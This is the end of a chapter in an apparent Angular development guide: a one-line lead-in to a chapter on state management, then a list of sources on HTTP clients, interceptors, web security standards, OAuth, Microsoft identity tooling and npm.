Next: the HTTP layer is solid, but the cart badge says 2, the cart page says 3 and the mini-cart says 1. On to [Chapter 10: State management architecture](#ng-state).

## Sources

- angular.dev, **HTTP client** guide (setup, requests, interceptors, testing): https://angular.dev/guide/http
- angular.dev, **Interceptors**: https://angular.dev/guide/http/interceptors
- angular.dev, **Security** (sanitisation, CSP, Trusted Types, XSRF): https://angular.dev/best-practices/security
- angular.dev, **Hydration** (HTTP transfer cache): https://angular.dev/guide/hydration
- angular.dev, **Server-side and hybrid rendering**: https://angular.dev/guide/ssr
- Angular blog (v22 release notes): https://blog.angular.dev/
- RxJS documentation (`retry`, `timeout`, `shareReplay`, `share`): https://rxjs.dev/
- IETF, **RFC 9457 Problem Details for HTTP APIs**: https://www.rfc-editor.org/rfc/rfc9457
- IETF, **RFC 7636 PKCE**: https://www.rfc-editor.org/rfc/rfc7636
- IETF, **RFC 9700 OAuth 2.0 Security Best Current Practice**: https://www.rfc-editor.org/rfc/rfc9700
- IETF, **OAuth 2.0 for Browser-Based Applications** (draft): https://datatracker.ietf.org/doc/draft-ietf-oauth-browser-based-apps/
- W3C, **Trace Context**: https://www.w3.org/TR/trace-context/
- MDN, **Content Security Policy**: https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP
- MDN, **Trusted Types API**: https://developer.mozilla.org/en-US/docs/Web/API/Trusted_Types_API
- MDN, **CORS**: https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS
- MDN, **Set-Cookie** (`HttpOnly`, `Secure`, `SameSite`): https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Set-Cookie
- OWASP, **CSRF Prevention Cheat Sheet**: https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html
- OWASP, **XSS Prevention Cheat Sheet**: https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
- Microsoft Learn, **Prevent CSRF attacks in ASP.NET Core**: https://learn.microsoft.com/aspnet/core/security/anti-request-forgery
- Microsoft Learn, **Handle errors in ASP.NET Core APIs** (ProblemDetails): https://learn.microsoft.com/aspnet/core/web-api/handle-errors
- Microsoft Learn, **Microsoft identity platform**: https://learn.microsoft.com/entra/identity-platform/
- MSAL for JavaScript (MSAL Browser and MSAL Angular): https://github.com/AzureAD/microsoft-authentication-library-for-js
- Microsoft Learn, **Application Insights JavaScript SDK**: https://learn.microsoft.com/azure/azure-monitor/app/javascript-sdk
- Microsoft Learn, **Configure Azure Static Web Apps**: https://learn.microsoft.com/azure/static-web-apps/configuration
- AWS Architecture Blog, **Exponential Backoff and Jitter**: https://aws.amazon.com/blogs/architecture/exponential-backoff-and-jitter/
- npm Docs, **npm audit** and **npm ci**: https://docs.npmjs.com/cli/commands/npm-audit and https://docs.npmjs.com/cli/commands/npm-ci
